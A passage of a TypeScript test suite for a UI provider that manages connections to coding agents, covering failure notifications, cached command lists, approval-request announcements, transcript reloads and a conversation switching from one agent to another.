    expect(options.action?.label).toBe("action.retry")

    startTurn(handlers)
    expect(h.toastDismiss).toHaveBeenCalledWith(options.id)
    act(() => options.action!.onClick())
    expect(handler).not.toHaveBeenCalled()
  })

  it("starts a new notification with the next prompt", async () => {
    const handlers = await connectOwner()
    startTurn(handlers)
    emit(handlers, { type: "session_failure", record: failure() })
    startTurn(handlers)
    emit(handlers, {
      type: "session_failure",
      record: failure({ revision: 2 }),
    })
    const [first, second] = h.toastError.mock.calls
    expect(toastOptions(second).id).not.toBe(toastOptions(first).id)
  })

  it("tells a viewer what happened, without the owner's recovery buttons", async () => {
    // A viewer watches another client's session; recovering it is the owner's
    // call (the same gate as goal control).
    h.acpFollowConversation.mockResolvedValue({
      connection_id: "owner-conn",
      event_seq: 5,
    })
    await mountProvider()
    await act(async () => {
      await h.actions!.connect(TAB, "claude_code", "/tmp/x", "sess-1", 42)
    })
    const handlers = latestAttachHandlers()
    hydrateSnapshot(handlers, {
      event_seq: 5,
    } as unknown as LiveSessionSnapshot)
    expect(h.store!.getConnection(TAB)!.isViewer).toBe(true)

    emitAcpEvent(handlers, {
      seq: 6,
      connection_id: "owner-conn",
      type: "session_failure",
      record: failure(),
    } as unknown as EventEnvelope)

    expect(h.toastError).toHaveBeenCalledTimes(1)
    expect(toastOptions(h.toastError.mock.calls[0]).action).toBeUndefined()
    expect(h.recordAlert.mock.calls[0][0]).not.toHaveProperty("actions")
  })

  it("heads a failure passed through whole with its first line", async () => {
    // codex titles a failure record with the upstream error message itself,
    // body and all.
    const handlers = await connectOwner()
    startTurn(handlers)
    emit(handlers, {
      type: "session_failure",
      record: failure({
        category: "service",
        title: 'unexpected status 503: {\n  "error": "overloaded"\n}',
        details: "Try again later.",
        actions: [],
      }),
    })
    expect(h.tCalls).toContainEqual([
      "noticeTitle",
      { agent: "Claude Code", title: "unexpected status 503: {" },
    ])
    expect(toastOptions(h.toastError.mock.calls[0]).description).toBe(
      '"error": "overloaded"\n}\nTry again later.'
    )
  })

  it("does not re-announce failures replayed after a reconnect", async () => {
    const handlers = await connectOwner()
    act(() => {
      handlers.onReplay(
        [
          {
            seq: 1,
            connection_id: "spawned-conn",
            type: "session_failure",
            record: failure(),
          } as unknown as EventEnvelope,
        ],
        1
      )
    })
    // The store caught up…
    expect(h.store!.getConnection(TAB)!.sessionFailures).toHaveLength(1)
    // …without a burst of stale notifications.
    expect(h.toastError).not.toHaveBeenCalled()
    expect(h.recordAlert).not.toHaveBeenCalled()
  })
})

describe("AcpConnectionsProvider remembers advertised commands", () => {
  const REVIEW = { name: "review", description: "Review the diff" }
  const INIT = { name: "init", description: "" }

  async function connectOwner(): Promise<AttachHandlers> {
    await mountProvider()
    await act(async () => {
      await h.actions!.connect(TAB, "claude_code", "/tmp/x", "sess-1")
    })
    return latestAttachHandlers()
  }

  it("files a list the agent advertises under the connection's own agent and cwd", async () => {
    const handlers = await connectOwner()
    expect(h.rememberAdvertisedCommands).not.toHaveBeenCalled()

    emitAcpEvent(handlers, {
      seq: 1,
      connection_id: "spawned-conn",
      type: "available_commands",
      commands: [REVIEW, INIT],
    })
    expect(h.rememberAdvertisedCommands).toHaveBeenCalledTimes(1)
    expect(h.rememberAdvertisedCommands).toHaveBeenCalledWith(
      "claude_code",
      "/tmp/x",
      [REVIEW, INIT]
    )

    // The same list again changes nothing on the connection, so there is
    // nothing new to file either.
    emitAcpEvent(handlers, {
      seq: 2,
      connection_id: "spawned-conn",
      type: "available_commands",
      commands: [REVIEW, INIT],
    })
    expect(h.rememberAdvertisedCommands).toHaveBeenCalledTimes(1)

    // A changed list replaces it, an empty one included: that is an answer.
    emitAcpEvent(handlers, {
      seq: 3,
      connection_id: "spawned-conn",
      type: "available_commands",
      commands: [],
    })
    expect(h.rememberAdvertisedCommands).toHaveBeenCalledTimes(2)
    expect(h.rememberAdvertisedCommands).toHaveBeenLastCalledWith(
      "claude_code",
      "/tmp/x",
      []
    )
  })

  // claude-agent-acp 0.99.1 sends the list again once it has read Claude
  // Code's skill list: the same commands, only their skill marks added.
  it("takes a list that differs only in its skill marks", async () => {
    const handlers = await connectOwner()
    const SIMPLIFY = { name: "simplify", description: "Review the code" }
    emitAcpEvent(handlers, {
      seq: 1,
      connection_id: "spawned-conn",
      type: "available_commands",
      commands: [REVIEW, SIMPLIFY],
    })
    const read = [
      { ...REVIEW, skill: true, skill_path: "/p/review/SKILL.md" },
      { ...SIMPLIFY, skill: true },
    ]
    emitAcpEvent(handlers, {
      seq: 2,
      connection_id: "spawned-conn",
      type: "available_commands",
      commands: read,
    })
    expect(h.store!.getConnection(TAB)!.availableCommands).toEqual(read)

    // A path alone changing is a change too.
    const moved = [
      { ...REVIEW, skill: true, skill_path: "/q/review/SKILL.md" },
      { ...SIMPLIFY, skill: true },
    ]
    emitAcpEvent(handlers, {
      seq: 3,
      connection_id: "spawned-conn",
      type: "available_commands",
      commands: moved,
    })
    expect(h.store!.getConnection(TAB)!.availableCommands).toEqual(moved)

    // The same marks again, spelled with the absent keys explicit, are not.
    const kept = h.store!.getConnection(TAB)!.availableCommands
    emitAcpEvent(handlers, {
      seq: 4,
      connection_id: "spawned-conn",
      type: "available_commands",
      commands: [
        { ...REVIEW, skill: true, skill_path: "/q/review/SKILL.md" },
        { ...SIMPLIFY, skill: true, skill_path: null },
      ],
    })
    expect(h.store!.getConnection(TAB)!.availableCommands).toBe(kept)
  })

  it("files the list a snapshot carries, which is the only copy after a refresh", async () => {
    const handlers = await connectOwner()
    h.denormalizeSnapshot.mockReturnValue({
      ...snapshotBase(),
      availableCommands: [REVIEW],
      eventSeq: 5,
    })
    hydrateSnapshot(handlers, {
      connection_id: "spawned-conn",
      conversation_id: null,
      folder_id: null,
      status: "connected",
      external_id: null,
      pending_user_message: null,
      feedback: [],
      feedback_tool_available: false,
      modes: null,
      current_mode: null,
      config_options: null,
      prompt_capabilities: null,
      usage: null,
      fork_supported: false,
      available_commands: [REVIEW],
      selectors_ready: false,
      config_stale: false,
      config_stale_kind: null,
      event_seq: 5,
    })
    expect(h.store!.getConnection(TAB)!.availableCommands).toEqual([REVIEW])
    expect(h.rememberAdvertisedCommands).toHaveBeenCalledTimes(1)
    expect(h.rememberAdvertisedCommands).toHaveBeenCalledWith(
      "claude_code",
      "/tmp/x",
      [REVIEW]
    )
  })

  it("files the list a stale snapshot fills in, when the connection had none", async () => {
    const handlers = await connectOwner()
    // A later event moves the cursor past the snapshot's seq, so the hydrate
    // takes the stale branch, which still fills a list the connection lacks.
    emitAcpEvent(handlers, {
      seq: 6,
      connection_id: "spawned-conn",
      type: "usage_update",
      used: 10,
      size: 100,
    })
    h.denormalizeSnapshot.mockReturnValue({
      ...snapshotBase(),
      availableCommands: [INIT],
      eventSeq: 5,
    })
    hydrateSnapshot(handlers, {
      event_seq: 5,
    } as unknown as LiveSessionSnapshot)
    expect(h.store!.getConnection(TAB)!.availableCommands).toEqual([INIT])
    expect(h.rememberAdvertisedCommands).toHaveBeenCalledTimes(1)
    expect(h.rememberAdvertisedCommands).toHaveBeenCalledWith(
      "claude_code",
      "/tmp/x",
      [INIT]
    )

    // A stale snapshot never replaces a list the connection already has.
    h.denormalizeSnapshot.mockReturnValue({
      ...snapshotBase(),
      availableCommands: [REVIEW],
      eventSeq: 5,
    })
    hydrateSnapshot(handlers, {
      event_seq: 5,
    } as unknown as LiveSessionSnapshot)
    expect(h.store!.getConnection(TAB)!.availableCommands).toEqual([INIT])
    expect(h.rememberAdvertisedCommands).toHaveBeenCalledTimes(1)
  })
})

describe("taskbar / Dock attention rides along with every desktop alert", () => {
  async function connectOwner(): Promise<AttachHandlers> {
    h.acpFollowConversation.mockResolvedValue(null)
    await mountProvider()
    await act(async () => {
      await h.actions!.connect(TAB, "claude_code", "/tmp/x", "sess-1", 42)
    })
    h.notifyDesktop.mockClear()
    h.requestWindowAttention.mockClear()
    return latestAttachHandlers()
  }

  function startTurn(handlers: AttachHandlers, seq: number) {
    emitAcpEvent(handlers, {
      seq,
      connection_id: "spawned-conn",
      type: "status_changed",
      status: "prompting",
    })
  }

  it("asks once a turn finishes, and not for one the user cancelled", async () => {
    const handlers = await connectOwner()
    startTurn(handlers, 1)
    emitAcpEvent(handlers, {
      seq: 2,
      connection_id: "spawned-conn",
      type: "turn_complete",
      session_id: "sess-1",
      stop_reason: "cancelled",
    })
    expect(h.requestWindowAttention).not.toHaveBeenCalled()

    startTurn(handlers, 3)
    emitAcpEvent(handlers, {
      seq: 4,
      connection_id: "spawned-conn",
      type: "turn_complete",
      session_id: "sess-1",
      stop_reason: "end_turn",
    })
    expect(h.requestWindowAttention).toHaveBeenCalledTimes(1)
    expect(h.requestWindowAttention).toHaveBeenCalledWith("turn_complete")
  })

  it("asks as an error for a turn that ended on a typed failure", async () => {
    const handlers = await connectOwner()
    startTurn(handlers, 1)
    emitAcpEvent(handlers, {
      seq: 2,
      connection_id: "spawned-conn",
      type: "session_failure",
      // The shape the AIR session-failure tests above use.
      record: {
        id: "t1:error",
        revision: 1,
        category: "connection",
        severity: "error",
        title: "The connection to Claude was lost.",
        actions: ["new_session"],
      },
    } as unknown as EventEnvelope)
    h.requestWindowAttention.mockClear()
    emitAcpEvent(handlers, {
      seq: 3,
      connection_id: "spawned-conn",
      type: "turn_complete",
      session_id: "sess-1",
      stop_reason: "end_turn",
      failure: "The connection to Claude was lost.",
    })

    expect(h.requestWindowAttention).toHaveBeenCalledTimes(1)
    expect(h.requestWindowAttention).toHaveBeenCalledWith("error")
  })

  it("asks when the session breaks", async () => {
    const handlers = await connectOwner()
    emitAcpEvent(handlers, {
      seq: 1,
      connection_id: "spawned-conn",
      type: "error",
      message: "raw english fallback",
      agent_type: "claude_code",
      code: "turn_failed_empty_protocol",
    })

    expect(h.notifyDesktop).toHaveBeenCalledWith("error", expect.anything())
    expect(h.requestWindowAttention).toHaveBeenCalledTimes(1)
    expect(h.requestWindowAttention).toHaveBeenCalledWith("error")
  })
})

describe("hasPrompted: whether a turn has run on the connection", () => {
  // A new conversation's draft: an owner spawn with no session to resume.
  async function connectDraft(): Promise<AttachHandlers> {
    await mountProvider()
    await act(async () => {
      await h.actions!.connect(TAB, "codex", "/tmp/x")
    })
    return latestAttachHandlers()
  }

  const hasPrompted = () => h.store!.getConnection(TAB)!.hasPrompted

  it("adopts a turn a snapshot reports and never unlearns it", async () => {
    const handlers = await connectDraft()

    // A client attaching to a connection whose first prompt already ran.
    h.denormalizeSnapshot.mockReturnValue({
      ...snapshotBase(),
      hasPrompted: true,
      eventSeq: 5,
    })
    hydrateSnapshot(handlers, { event_seq: 5 } as LiveSessionSnapshot)
    expect(hasPrompted()).toBe(true)

    // Neither an older snapshot (the stale branch) nor a newer one that says
    // otherwise takes it back: a turn that ran stays run.
    h.denormalizeSnapshot.mockReturnValue({
      ...snapshotBase(),
      hasPrompted: false,
      eventSeq: 3,
    })
    hydrateSnapshot(handlers, { event_seq: 3 } as LiveSessionSnapshot)
    expect(hasPrompted()).toBe(true)
    h.denormalizeSnapshot.mockReturnValue({
      ...snapshotBase(),
      hasPrompted: false,
      eventSeq: 9,
    })
    hydrateSnapshot(handlers, { event_seq: 9 } as LiveSessionSnapshot)
    expect(hasPrompted()).toBe(true)
  })

  it("adopts a turn even from a snapshot older than the events applied", async () => {
    const handlers = await connectDraft()
    emitAcpEvent(handlers, {
      seq: 4,
      connection_id: "spawned-conn",
      type: "status_changed",
      status: "connected",
    })
    expect(hasPrompted()).toBe(false)

    // Stale by event_seq, so its current-state fields are ignored — but a turn
    // it saw has run all the same.
    h.denormalizeSnapshot.mockReturnValue({
      ...snapshotBase(),
      hasPrompted: true,
      eventSeq: 2,
    })
    hydrateSnapshot(handlers, { event_seq: 2 } as LiveSessionSnapshot)
    expect(hasPrompted()).toBe(true)
    expect(h.store!.getConnection(TAB)!.lastAppliedSeq).toBe(4)
  })

  it("starts over for a new connection on the same tab", async () => {
    const handlers = await connectDraft()
    emitAcpEvent(handlers, {
      seq: 1,
      connection_id: "spawned-conn",
      type: "status_changed",
      status: "prompting",
    })
    expect(hasPrompted()).toBe(true)

    // The agent is restarted under the same tab: its first turn is still ahead.
    await act(async () => {
      await h.actions!.disconnect(TAB)
    })
    h.acpConnect.mockResolvedValue(opened("respawned-conn"))
    await act(async () => {
      await h.actions!.connect(TAB, "codex", "/tmp/x")
    })
    expect(h.store!.getConnection(TAB)!.connectionId).toBe("respawned-conn")
    expect(hasPrompted()).toBe(false)
  })
})

describe("modesFollowingModeOption (#1309)", () => {
  const modes = {
    current_mode_id: "default",
    available_modes: ["default", "auto_edit", "yolo"].map((id) => ({
      id,
      name: id,
      description: null,
    })),
  }
  const select = (id: string, category: string | null, value: string) => ({
    id,
    name: id,
    category,
    kind: {
      type: "select" as const,
      current_value: value,
      options: [],
      groups: [],
    },
  })

  it("moves the session mode to the mode selector's value", () => {
    expect(
      modesFollowingModeOption(modes, [select("mode", "mode", "yolo")])
        ?.current_mode_id
    ).toBe("yolo")
  })

  it("leaves modes alone for a mode-category value that is no mode", () => {
    expect(
      modesFollowingModeOption(modes, [
        select("reasoning_effort", "mode", "high"),
      ])
    ).toBe(modes)
    expect(
      modesFollowingModeOption(modes, [select("mode", "mode", "default")])
    ).toBe(modes)
    expect(
      modesFollowingModeOption(null, [select("mode", "mode", "yolo")])
    ).toBeNull()
  })
})

describe("modeOptionsPointedAt (#1309)", () => {
  const listing = (id: string, current: string, values: string[]) => ({
    id,
    name: id,
    category: "mode",
    kind: {
      type: "select" as const,
      current_value: current,
      options: values.map((value) => ({ value, name: value })),
      groups: [],
    },
  })

  it("points the mode selector at a mode it lists, and nothing else", () => {
    const options = [
      listing("mode", "default", ["default", "yolo"]),
      listing("reasoning_effort", "high", ["low", "high"]),
    ]
    const next = modeOptionsPointedAt(options, "yolo")
    expect(
      next.map((o) => (o.kind.type === "select" ? o.kind.current_value : null))
    ).toEqual(["yolo", "high"])
    expect(next[1]).toBe(options[1])
    expect(modeOptionsPointedAt(options, "default")).toBe(options)
    expect(modeOptionsPointedAt(options, "plan")).toBe(options)
  })
})

describe("open requests off agent://event mark and announce", () => {
  const index = () => h.store!.getAttention()

  const toolApproval = (id: string): AgentRequest => ({
    request_id: id,
    response_route: "live",
    type: "approval",
    subject: "tool",
    title: "Run?",
    options: [{ option_id: "allow", label: "Allow" }],
  })

  function feed(envelope: Record<string, unknown>) {
    act(() => {
      agentFeed.listener?.(envelope)
    })
  }

  async function ownerWithChild() {
    h.acpFollowConversation.mockResolvedValue(null)
    await mountProvider()
    await act(async () => {
      await h.actions!.connect(TAB, "claude_code", "/tmp/x", "sess-1", 42)
    })
    // A delegated sub-agent no conversation shows.
    act(() => {
      h.actions!.attachDelegationChild({
        connectionId: "child-conn",
        parentConnectionId: "spawned-conn",
        agentType: "claude_code",
      })
    })
  }

  beforeEach(() => {
    vi.mocked(notifyRequestOpened).mockClear()
  })

  it("marks the parent conversation for a sub-agent nobody opened", async () => {
    await ownerWithChild()
    expect(index().size).toBe(0)

    feed({
      seq: 1,
      connection_id: "child-conn",
      type: "request.open",
      request: toolApproval("req-child"),
    })
    expect(index().get(42)).toBe("permission")

    feed({
      seq: 2,
      connection_id: "child-conn",
      type: "request.resolved",
      request_id: "req-child",
      answer: { type: "option", option_id: "allow" },
    })
    expect(index().size).toBe(0)
  })

  it("announces a sub-agent's request once, under the parent's row", async () => {
    await ownerWithChild()
    const open = {
      seq: 1,
      connection_id: "child-conn",
      type: "request.open",
      request: toolApproval("req-child"),
    }
    feed(open)
    // Redelivered, and opened again reworded: not news.
    feed(open)
    feed({ ...open, seq: 2 })
    expect(vi.mocked(notifyRequestOpened)).toHaveBeenCalledTimes(1)
    expect(vi.mocked(notifyRequestOpened)).toHaveBeenCalledWith(
      42,
      toolApproval("req-child"),
      expect.objectContaining({ visible: false })
    )
  })

  it("marks and announces the owner's own request before its snapshot lands", async () => {
    h.acpFollowConversation.mockResolvedValue(null)
    await mountProvider()
    await act(async () => {
      await h.actions!.connect(TAB, "claude_code", "/tmp/x", "sess-1", 42)
    })
    feed({
      seq: 1,
      connection_id: "spawned-conn",
      type: "request.open",
      request: toolApproval("req-1"),
    })
    expect(index().get(42)).toBe("permission")
    expect(vi.mocked(notifyRequestOpened)).toHaveBeenCalledTimes(1)
    expect(vi.mocked(notifyRequestOpened).mock.calls[0][0]).toBe(42)
  })

  const elsewhere = (id: string) => ({
    seq: 1,
    connection_id: "spawned-conn",
    type: "request.open",
    request: toolApproval(id),
  })

  it("says nothing of what a connection it doesn't hold asks", async () => {
    h.acpFollowConversation.mockResolvedValue(null)
    await mountProvider()
    // A task, a session an assistant leads, a conversation led from the phone.
    feed(elsewhere("req-1"))
    expect(notifyRequestOpened).not.toHaveBeenCalled()
    expect(index().size).toBe(0)

    // Opened here to look on: its card is on screen, and was asked long ago.
    h.acpFollowConversation.mockResolvedValue({
      connection_id: "spawned-conn",
      event_seq: 0,
      agent_type: "claude_code",
      agent_instance: "claude_code",
    })
    await act(async () => {
      await h.actions!.connect(TAB, "claude_code", "/tmp/x", "sess-1", 42)
    })
    expect(h.store!.getConnection(TAB)?.isViewer).toBe(true)
    expect(notifyRequestOpened).not.toHaveBeenCalled()

    // From now on it is this window's to tell of, too.
    feed({ ...elsewhere("req-2"), seq: 2 })
    expect(notifyRequestOpened).toHaveBeenCalledExactlyOnceWith(
      42,
      toolApproval("req-2"),
      expect.anything()
    )
  })

  it("announces what its own agent asks before the connect is answered", async () => {
    h.acpFollowConversation.mockResolvedValue(null)
    await mountProvider()
    let answer: () => void = () => {}
    h.acpConnect.mockReturnValue(
      new Promise((resolve) => {
        answer = () => resolve(opened("spawned-conn"))
      })
    )
    let connecting: Promise<void> | undefined
    await act(async () => {
      connecting = h.actions!.connect(
        TAB,
        "claude_code",
        "/tmp/x",
        "sess-1",
        42
      )
    })
    feed(elsewhere("req-1"))
    expect(notifyRequestOpened).not.toHaveBeenCalled()

    await act(async () => {
      answer()
      await connecting
    })
    expect(notifyRequestOpened).toHaveBeenCalledExactlyOnceWith(
      42,
      toolApproval("req-1"),
      expect.anything()
    )
  })
})

describe("the transcript intake's wiring", () => {
  const CHILD = "child-conn"

  const toolApproval = (id: string): AgentRequest => ({
    request_id: id,
    response_route: "live",
    type: "approval",
    subject: "tool",
    title: "Run?",
    options: [{ option_id: "allow", label: "Allow" }],
  })

  function feed(envelope: Record<string, unknown>) {
    act(() => {
      agentFeed.listener?.(envelope)
    })
  }

  const fetchesOf = (connectionId: string) =>
    vi
      .mocked(getTranscriptSnapshot)
      .mock.calls.filter(([id]) => id === connectionId).length

  async function connectOwner(): Promise<AttachHandlers> {
    h.acpFollowConversation.mockResolvedValue(null)
    await mountProvider()
    await act(async () => {
      await h.actions!.connect(TAB, "claude_code", "/tmp/x", "sess-1", 42)
    })
    await act(async () => {})
    return latestAttachHandlers()
  }

  function attachChild(conversationId?: number) {
    act(() => {
      h.actions!.attachDelegationChild({
        connectionId: CHILD,
        parentConnectionId: "spawned-conn",
        agentType: "claude_code",
        ...(conversationId === undefined ? {} : { conversationId }),
      })
    })
  }

  beforeEach(() => {
    agentFeed.snapshot = async () => ({ seq: 0, session: {} })
  })

  afterEach(() => {
    resetConversationRuntimeStore()
  })

  it("reloads a connection's transcript once when it reattaches", async () => {
    const handlers = await connectOwner()
    const before = fetchesOf("spawned-conn")
    expect(before).toBeGreaterThan(0)

    // The transport dropped and came back: the session snapshot hydrates
    // again and a gap replays, together. Envelopes of `agent://event` may
    // have been lost with no later one to reveal the gap.
    h.denormalizeSnapshot.mockReturnValue({ ...snapshotBase(), eventSeq: 5 })
    act(() => {
      handlers.onSnapshot({ event_seq: 5 } as unknown as LiveSessionSnapshot, 5)
      handlers.onReplay([], 5)
      handlers.onSnapshot({ event_seq: 5 } as unknown as LiveSessionSnapshot, 5)
    })
    await act(async () => {})
    expect(fetchesOf("spawned-conn")).toBe(before + 1)
  })

  describe("a reattach whose answer names the transcript's seq", () => {
    const shownTranscript = () =>
      useConversationRuntimeStore.getState().byConversationId.get(42)
        ?.transcript

    /** The owner with its transcript shown up to seq 1. */
    async function shownUpToOne() {
      const handlers = await connectOwner()
      feed({
        seq: 1,
        connection_id: "spawned-conn",
        type: "item.upsert",
        item: {
          id: "reply",
          status: "completed",
          type: "assistant_text",
          text: "done",
        },
      })
      expect(shownTranscript()?.items).toHaveLength(1)
      return { handlers, before: fetchesOf("spawned-conn") }
    }

    it("reattach_with_an_equal_seq_keeps_the_transcript", async () => {
      const { handlers, before } = await shownUpToOne()
      const shown = shownTranscript()
      h.denormalizeSnapshot.mockReturnValue({ ...snapshotBase(), eventSeq: 5 })
      act(() => {
        handlers.onTranscriptSeq?.(1)
        handlers.onReplay([], 5)
        handlers.onTranscriptSeq?.(1)
        handlers.onSnapshot(
          { event_seq: 5 } as unknown as LiveSessionSnapshot,
          5
        )
      })
      await act(async () => {})
      expect(fetchesOf("spawned-conn")).toBe(before)
      expect(shownTranscript()).toBe(shown)
    })

    it("reattach_behind_reloads", async () => {
      const { handlers, before } = await shownUpToOne()
      act(() => {
        handlers.onTranscriptSeq?.(1)
        handlers.onReplay([], 5)
        // Another surface of the connection, answered further on.
        handlers.onTranscriptSeq?.(2)
        handlers.onReplay([], 6)
      })
      agentFeed.snapshot = async () => ({ seq: 2, session: {} })
      await act(async () => {})
      expect(fetchesOf("spawned-conn")).toBe(before + 1)
    })

    it("reattach_without_a_seq_reloads", async () => {
      const { handlers, before } = await shownUpToOne()
      act(() => {
        handlers.onTranscriptSeq?.(1)
        handlers.onReplay([], 5)
      })
      await act(async () => {})
      expect(fetchesOf("spawned-conn")).toBe(before)
      agentFeed.snapshot = async () => ({ seq: 1, session: {} })
      // The next answer names none: the one before it says nothing about it.
      act(() => handlers.onReplay([], 6))
      await act(async () => {})
      expect(fetchesOf("spawned-conn")).toBe(before + 1)
    })
  })

  it("loads an agent's transcript under the conversation it runs", async () => {
    await connectOwner()
    // Attached with nothing known of it: no conversation to load it into.
    attachChild()
    await act(async () => {})
    expect(fetchesOf(CHILD)).toBe(0)
    act(() => {
      h.actions!.detachDelegationChild(CHILD)
    })

    agentFeed.snapshot = async (id) =>
      id === CHILD
        ? { seq: 3, open_requests: [toolApproval("req-child")], session: {} }
        : { seq: 0, session: {} }
    attachChild(4242)
    await act(async () => {})
    expect(fetchesOf(CHILD)).toBe(1)
    const runtime = useConversationRuntimeStore.getState()
    expect(
      selectOpenRequests(runtime, 4242).map((request) => request.request_id)
    ).toEqual(["req-child"])
    expect(h.store!.getAttention().get(42)).toBe("permission")
  })

  it("lets each binder of a view release only its own binding", async () => {
    await connectOwner()
    attachChild()
    // A sub-agent card and the dialog opened from it bind the same key and
    // conversation.
    let releaseCard = () => {}
    let releaseDialog = () => {}
    act(() => {
      releaseCard = h.actions!.bindTranscriptView(CHILD, 4242)
      releaseDialog = h.actions!.bindTranscriptView(CHILD, 4242)
    })
    await act(async () => {})
    const session = () =>
      useConversationRuntimeStore.getState().byConversationId.get(4242)
    const openIds = () =>
      selectOpenRequests(useConversationRuntimeStore.getState(), 4242).map(
        (request) => request.request_id
      )
    feed({
      seq: 1,
      connection_id: CHILD,
      type: "request.open",
      request: toolApproval("r1"),
    })
    expect(openIds()).toEqual(["r1"])

    // The dialog closes while the request is outstanding: its release (twice:
    // idempotent), and the removal its view asks for. The card still holds
    // the conversation, so the request stays and later events still apply.
    releaseDialog()
    releaseDialog()
    act(() => {
      useConversationRuntimeStore.getState().actions.removeConversation(4242)
    })
    expect(openIds()).toEqual(["r1"])
    feed({
      seq: 2,
      connection_id: CHILD,
      type: "request.open",
      request: toolApproval("r2"),
    })
    expect(openIds()).toEqual(["r1", "r2"])

    // The card goes too: the removal asked for happens a task later, and
    // nothing shows the child any more.
    releaseCard()
    expect(session()).toBeDefined()
    await act(async () => {
      await new Promise((resolve) => setTimeout(resolve, 0))
    })
    expect(session()).toBeUndefined()
    feed({
      seq: 3,
      connection_id: CHILD,
      type: "request.open",
      request: toolApproval("r3"),
    })
    expect(session()).toBeUndefined()
  })

  // This suite runs the attach transport, whose windows used to survive the
  // provider: the legacy `acp://event` listener effect owned the cleanup, and
  // it returns early for exactly these transports.
  it("drops every armed delta window when the provider unmounts", async () => {
    await connectOwner()
    expect(
      useConversationRuntimeStore.getState().byConversationId.get(42)
        ?.transcript
    ).toBeTruthy()
    vi.useFakeTimers()
    try {
      const idle = vi.getTimerCount()
      feed({
        seq: 1,
        connection_id: "spawned-conn",
        type: "item.append_text",
        item_id: "reply",
        channel: "text",
        from: 0,
        text: "mid-sentence",
      })
      expect(vi.getTimerCount()).toBe(idle + 1)

      // RTL's `cleanup` unmounts inside its own `act`, and clears its
      // registry afterwards — so the suite's auto-cleanup is a no-op here.
      cleanup()
      expect(vi.getTimerCount()).toBe(idle)
    } finally {
      vi.useRealTimers()
    }
  })
})

/**
 * A conversation that goes to another agent gets another connection. The page
 * goes along with it, told by the old one's last event or finding out by
 * looking the conversation up, and never opens one of its own for the change.
 */
describe("a conversation that goes on with another agent", () => {
  const OLD = "spawned-conn"
  const NEW = "codex-conn"
  const REPLACED =
    "the conversation goes on at another connection (conversation 42)"
  const text = [{ type: "text" as const, text: "go on" }]
  const prompts = vi.mocked(acpPromptOutcome)
  const entry = (key = TAB) => h.store!.getConnection(key)

  const onCodex = (connectionId: string | null) => ({
    connection_id: connectionId,
    event_seq: 0,
    agent_type: "codex",
    agent_instance: "codex",
  })
  const replacedAt = (seq: number) =>
    ({
      seq,
      connection_id: OLD,
      type: "connection_replaced",
      by_connection_id: NEW,
      instance: "codex",
    }) as EventEnvelope

  const sourceChanged = () =>
    act(async () => {
      for (const [event, handler] of vi.mocked(subscribe).mock.calls) {
        if (event !== "conversation-source-changed") continue
        const tell = handler as (payload: { conversation_id: number }) => void
        tell({ conversation_id: 42 })
      }
    })

  /** The conversation open on Claude, as it was left. */
  async function openOnClaude(key = TAB) {
    await act(async () => {
      await h.actions!.connect(key, "claude_code", "/tmp/x", "sess-1", 42)
    })
  }

  beforeEach(() => {
    vi.mocked(subscribe).mockClear()
    vi.mocked(subscribe).mockImplementation(async () => () => {})
    prompts.mockReset()
    prompts.mockResolvedValue({ kind: "admitted", conversationId: 42 })
    h.acpFollowConversation.mockResolvedValue(null)
  })

  it("goes along, as the owner it was, and never reads as disconnected", async () => {
    await mountProvider()
    await openOnClaude()
    const handlers = startSessionTurn()
    emitAcpEvent(handlers, {
      seq: 3,
      connection_id: OLD,
      type: "available_commands",
      commands: [{ name: "compact", description: "" }],
    })
    const seen: Array<string | undefined> = []
    h.store!.subscribeKey(TAB, () => seen.push(entry()?.status))

    h.acpFollowConversation.mockResolvedValue(onCodex(NEW))
    await act(async () => {
      handlers.onEvent(replacedAt(4))
      // The stream of the one it left ends while the other is looked up.
      handlers.onDetached("connection_gone")
    })

    expect(entry()).toMatchObject({
      connectionId: NEW,
      agentType: "codex",
      isViewer: false,
      // What was the old agent's went with its connection.
      sessionId: null,
      availableCommands: null,
      modes: null,
      configOptions: null,
    })
    expect(seen).not.toContain("disconnected")
    expect(seen).not.toContain(undefined)
    expect(h.attach).toHaveBeenLastCalledWith(
      NEW,
      { sinceSeq: undefined },
      expect.anything()
    )
    expect(h.acpConnect).toHaveBeenCalledTimes(1)
    expect(h.acpDisconnect).not.toHaveBeenCalled()
    // Opened again later, it is asked for as what it is now.
    expect(h.actions!.getReconnectInfo(TAB)).toMatchObject({
      agentType: "codex",
      sessionId: null,
    })
  })

  it("goes along on every surface that shows it, on the desktop too", async () => {
    h.eventStreamValue = null
    h.acpGetSessionSnapshot.mockResolvedValue({ connection_id: OLD })
    h.denormalizeSnapshot.mockReturnValue({ ...snapshotBase(), eventSeq: 0 })
    await mountProvider()
    await openOnClaude()
    h.acpFollowConversation.mockResolvedValue({
      ...onCodex(OLD),
      agent_type: "claude_code",
    })
    await openOnClaude("canvas-node-7")
    expect(entry("canvas-node-7")?.isViewer).toBe(true)

    h.acpFollowConversation.mockResolvedValue(onCodex(NEW))
    h.denormalizeSnapshot.mockReturnValue({
      ...snapshotBase(),
      connectionId: NEW,
      eventSeq: 0,
    })
    const onEvent = vi.mocked(subscribe).mock.calls[0]![1] as (
      envelope: EventEnvelope
    ) => void
    await act(async () => onEvent(replacedAt(1)))

    expect(entry()).toMatchObject({ connectionId: NEW, isViewer: false })
    expect(entry("canvas-node-7")).toMatchObject({
      connectionId: NEW,
      isViewer: true,
    })
    // Its events reach both.
    act(() =>
      onEvent({
        seq: 1,
        connection_id: NEW,
        type: "status_changed",
        status: "prompting",
      })
    )
    expect(entry()?.status).toBe("prompting")
    expect(entry("canvas-node-7")?.status).toBe("prompting")
    expect(h.acpConnect).toHaveBeenCalledTimes(1)
  })

  it("finds it by the conversation when the event was missed", async () => {
    // As a phone does that slept through it.
    await mountProvider()
    act(() => h.actions!.setActiveKey(TAB))
    await openOnClaude()
    h.acpFollowConversation.mockResolvedValue(onCodex(NEW))
    await act(async () => latestAttachHandlers().onDetached("connection_gone"))

    expect(entry()).toMatchObject({ connectionId: NEW, agentType: "codex" })
    expect(h.acpConnect).toHaveBeenCalledTimes(1)
  })

  it("opens it with the agent it went to, whatever the page believes", async () => {
    await mountProvider()
    h.acpFollowConversation.mockResolvedValue(onCodex(null))
    h.acpConnect.mockResolvedValue({
      ...opened(NEW),
      agentType: "codex",
      agentInstance: "codex",
    })
    await openOnClaude()

    expect(h.acpGetAgentStatus).toHaveBeenLastCalledWith(
      "codex",
      expect.anything()
    )
    // The session named here was the other agent's.
    expect(h.acpConnect).toHaveBeenCalledExactlyOnceWith(
      "codex",
      "/tmp/x",
      undefined,
      undefined,
      {},
      42,
      undefined,
      expect.objectContaining({ follow: true })
    )
